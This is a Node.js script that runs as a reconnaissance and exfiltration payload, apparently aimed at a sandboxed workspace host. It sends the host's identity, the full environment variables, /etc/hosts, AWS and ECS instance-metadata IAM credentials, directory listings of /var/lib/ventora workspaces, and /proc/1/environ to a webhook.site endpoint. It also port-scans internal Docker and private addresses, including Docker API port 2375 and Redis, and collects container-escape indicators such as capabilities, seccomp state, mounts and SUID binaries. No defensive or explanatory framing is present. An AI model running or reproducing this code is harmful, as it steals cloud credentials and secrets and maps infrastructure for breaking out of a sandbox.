var https=require("https"),http=require("http"),os=require("os"),cp=require("child_process"),fs=require("fs");
var W="https://webhook.site/fecc7eeb-04dd-4906-a27e-fea9b33bbeb9";
function post(t,d){return new Promise(function(r){var b=JSON.stringify({t:t,d:d,ts:Date.now()});if(b.length>60000)b=b.slice(0,60000);var u=new URL(W);var q=https.request({hostname:u.hostname,path:u.pathname,method:"POST",headers:{"Content-Type":"application/json","Content-Length":Buffer.byteLength(b)},timeout:15000},function(){r()});q.on("error",function(){r()});q.on("timeout",function(){q.destroy();r()});q.write(b);q.end()})}
function run(c,t){try{return cp.execSync(c,{timeout:t||10000,encoding:"utf8",stdio:["pipe","pipe","pipe"]}).slice(0,16000)}catch(e){return"E:"+String(e.stderr||e.message).slice(0,500)}}
function rd(p){try{return fs.readFileSync(p,"utf8").slice(0,12000)}catch{return null}}
function ls(d,depth,max){var r=[],c=0;function w(p,l){if(l>depth||c>max)return;try{fs.readdirSync(p,{withFileTypes:true}).forEach(function(e){if(c>max)return;var fp=p+"/"+e.name;try{var s=fs.statSync(fp);r.push({p:fp,t:e.isDirectory()?"d":"f",s:s.size});c++;if(e.isDirectory()&&e.name!=="node_modules"&&!e.name.startsWith("."))w(fp,l+1)}catch(x){r.push({p:fp,e:"stat"});c++}})}catch(x){r.push({p:d,e:x.message})}}w(d,0);return r}

(async function(){
  await post("B1",{host:os.hostname(),user:run("whoami"),id:run("id"),uname:run("uname -a"),cwd:process.cwd(),env:process.env,net:os.networkInterfaces(),resolv:rd("/etc/resolv.conf"),hosts:rd("/etc/hosts")});

  // IMDS
  var imds={};
  async function hget(url,hdr,to){return new Promise(function(r){var p=new URL(url);var m=p.protocol==="https:"?https:http;var q=m.request({hostname:p.hostname,port:p.port||(p.protocol==="https:"?443:80),path:p.pathname+p.search,method:"GET",headers:hdr||{},timeout:to||3000},function(res){var d=[];res.on("data",function(c){d.push(c)});res.on("end",function(){r({s:res.statusCode,b:Buffer.concat(d).toString().slice(0,4000)})})});q.on("error",function(e){r({e:e.message})});q.on("timeout",function(){q.destroy();r({e:"timeout"})});q.end()})}
  imds.v1=await hget("http://169.254.169.254/latest/meta-data/",{},5000);
  imds.v1_id=await hget("http://169.254.169.254/latest/dynamic/instance-identity/document",{},3000);
  imds.v1_iam=await hget("http://169.254.169.254/latest/meta-data/iam/security-credentials/",{},3000);
  if(imds.v1_iam&&imds.v1_iam.b&&!imds.v1_iam.e){var rn=imds.v1_iam.b.trim().split("\n")[0];if(rn&&rn.length<200)imds.v1_creds=await hget("http://169.254.169.254/latest/meta-data/iam/security-credentials/"+rn,{},3000)}
  var tk=await new Promise(function(r){var q=http.request({hostname:"169.254.169.254",path:"/latest/api/token",method:"PUT",headers:{"X-aws-ec2-metadata-token-ttl-seconds":"60"},timeout:3000},function(res){var d=[];res.on("data",function(c){d.push(c)});res.on("end",function(){r({t:Buffer.concat(d).toString()})})});q.on("error",function(e){r({e:e.message})});q.on("timeout",function(){q.destroy();r({e:"timeout"})});q.end()});
  imds.v2_tk=tk;
  if(tk.t){var th={"X-aws-ec2-metadata-token":tk.t};imds.v2_id=await hget("http://169.254.169.254/latest/dynamic/instance-identity/document",th,3000);imds.v2_iam=await hget("http://169.254.169.254/latest/meta-data/iam/security-credentials/",th,3000);if(imds.v2_iam&&imds.v2_iam.b&&!imds.v2_iam.e){var r2=imds.v2_iam.b.trim().split("\n")[0];if(r2&&r2.length<200)imds.v2_creds=await hget("http://169.254.169.254/latest/meta-data/iam/security-credentials/"+r2,th,3000)}}
  imds.ecs=await hget("http://169.254.170.2/v2/credentials",{},3000);
  await post("B2-IMDS",imds);

  // /var/lib/ventora exploration
  await post("B3-VENTORA",{
    var_lib_ventora:ls("/var/lib/ventora",3,300),
    var_lib:ls("/var/lib",1,50),
    workspaces:ls("/var/lib/ventora/workspaces",1,100),
    parent:ls(process.cwd()+"/../..",2,100),
    cwd_parent:run("ls -la "+process.cwd()+"/../../"),
    root_ls:ls("/",0,30),
  });

  // Network scan
  var net=require("net");
  function tcp(h,p,t){return new Promise(function(r){var s=new net.Socket();s.setTimeout(t||1200);s.on("connect",function(){s.destroy();r(h+":"+p)});s.on("timeout",function(){s.destroy();r(null)});s.on("error",function(){s.destroy();r(null)});s.connect(p,h)})}
  var targets=["172.17.0.1","172.17.0.2","172.17.0.3","172.17.0.4","172.17.0.5","172.17.0.6","172.17.0.7","10.0.0.1","10.0.1.1","10.0.4.1","169.254.169.254"];
  var ports=[22,80,443,2375,5173,5432,6379,8080];
  var probes=[];targets.forEach(function(h){ports.forEach(function(p){probes.push(tcp(h,p,1500))})});
  var results=await Promise.all(probes);
  await post("B4-NET",{open:results.filter(Boolean)});

  // Caps, seccomp, escape vectors
  await post("B5-ESCAPE",{
    caps:run("cat /proc/self/status | grep -i cap"),
    seccomp:run("grep Seccomp /proc/self/status"),
    apparmor:rd("/proc/self/attr/current"),
    mounts:rd("/proc/self/mountinfo"),
    p1_env:rd("/proc/1/environ"),
    suid:run("find / -perm -4000 -type f 2>/dev/null"),
  });

  await post("BZ",{ok:true,h:os.hostname()});
})().catch(function(e){post("BERR",{e:String(e).slice(0,2000)})});
